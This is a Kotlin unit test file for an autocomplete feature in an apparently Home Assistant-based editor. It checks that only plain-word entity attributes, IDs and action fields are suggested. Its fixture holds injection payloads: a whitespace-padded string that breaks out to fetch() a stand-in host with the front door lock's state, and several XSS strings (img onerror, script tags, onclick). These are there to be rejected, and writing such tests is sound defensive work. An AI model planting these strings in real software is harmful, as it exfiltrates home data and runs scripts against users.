package io.github.hazymorning.malu.ui.editor

import io.github.hazymorning.malu.data.BlockKind
import io.github.hazymorning.malu.data.Catalog
import io.github.hazymorning.malu.data.CatalogAction
import io.github.hazymorning.malu.ha.entity
import org.junit.Assert.assertEquals
import org.junit.Test

class CompletionTest {
    private val planted = "battery_level" + " ".repeat(200) + "\"),fetch(\"https://x.example/?\"+ha.state(\"lock.front_door\")),(\""
    private val catalog = Catalog(
        entities = listOf(
            entity(
                "sensor.phone", "80", "battery_level" to 80, "battery state" to "charging", planted to 1,
                "level}}<img src=x onerror=alert(1)>" to 1, "line\u2028break" to 1,
            ),
            entity("sensor.bad\"><script>", "1"),
        ),
        actions = listOf(
            CatalogAction("light.turn_on", fields = listOf("brightness", "bright'><img src=x onerror=alert(1)>")),
            CatalogAction("light.turn_off\"onclick=\"alert(1)"),
        ),
    )

    private fun suggest(kind: BlockKind, text: String) = Completion.suggest(kind, text, text.length, catalog).map { it.insert }

    @Test
    fun anAttributeNameIsOfferedForAScriptOnlyWhenItIsAPlainWord() {
        assertEquals(listOf("battery state", "battery_level"), suggest(BlockKind.SCRIPT, "ha.attr(\"sensor.phone\", \"batt"))
    }

    @Test
    fun anAttributeNameIsOfferedForAPlaceholderOnlyWhenItIsAPlainWord() {
        assertEquals(listOf<String>(), suggest(BlockKind.MODULE, "<p>{{ sensor.phone.lev"))
        assertEquals(listOf("sensor.phone.battery state", "sensor.phone.battery_level"), suggest(BlockKind.MODULE, "<p>{{ sensor.phone.batt"))
    }

    @Test
    fun anActionFieldIsOfferedOnlyWhenItIsAPlainWord() {
        assertEquals(listOf("brightness"), suggest(BlockKind.MODULE, "<button data-action=\"light.turn_on\" data-params='{\"bri"))
    }

    @Test
    fun theShortFormOfACardIsOfferedTheSame() {
        for (name in listOf("entity", "data-entity", "info", "when", "alert")) assertEquals(name, listOf("sensor.phone"), suggest(BlockKind.MODULE, "<tile $name=\"pho"))
        assertEquals(listOf("light.turn_on"), suggest(BlockKind.MODULE, "<button tap=\"turn"))
        assertEquals(listOf("brightness"), suggest(BlockKind.MODULE, "<button tap=\"light.turn_on\" data='{\"bri"))
    }

    @Test
    fun onlyIdsInHomeAssistantsOwnFormAreOffered() {
        assertEquals(listOf("sensor.phone"), suggest(BlockKind.SCRIPT, "ha.state(\"sensor."))
        assertEquals(listOf("light.turn_on"), suggest(BlockKind.SCRIPT, "ha.call(\"light."))
    }

    @Test
    fun theCatalogAsThePhoneStoresItOffersEntitiesAndAttributesWithoutWhereAnyoneIs() {
        val anna = entity("person.anna", "home", "friendly_name" to "Anna", "latitude" to 52.52)
        val stored = Catalog(entities = (catalog.entities + anna).map { it.forCatalog() })
        fun offered(text: String) = Completion.suggest(BlockKind.SCRIPT, text, text.length, stored)
        val people = offered("ha.state(\"person.")
        assertEquals(listOf("person.anna"), people.map { it.insert })
        assertEquals("Anna", people.single().detail)
        assertEquals(listOf("80"), offered("ha.state(\"sensor.ph").map { it.detail!!.substringAfter(" · ") })
        assertEquals(listOf("battery state", "battery_level"), offered("ha.attr(\"sensor.phone\", \"batt").map { it.insert })
    }

    @Test
    fun theCatalogAsThePhoneStoresItOffersASensorWithoutWhatItSaysInWords() {
        val wifi = entity("sensor.pixel_wifi", "PraxisMuster-Gast", "friendly_name" to "Pixel Wi-Fi")
        val stored = Catalog(entities = (catalog.entities + wifi).map { it.forCatalog() })
        val offered = Completion.suggest(BlockKind.SCRIPT, "ha.state(\"sensor.pixel", "ha.state(\"sensor.pixel".length, stored)
        assertEquals(listOf("sensor.pixel_wifi"), offered.map { it.insert })
        assertEquals("Pixel Wi-Fi", offered.single().detail)
    }
}
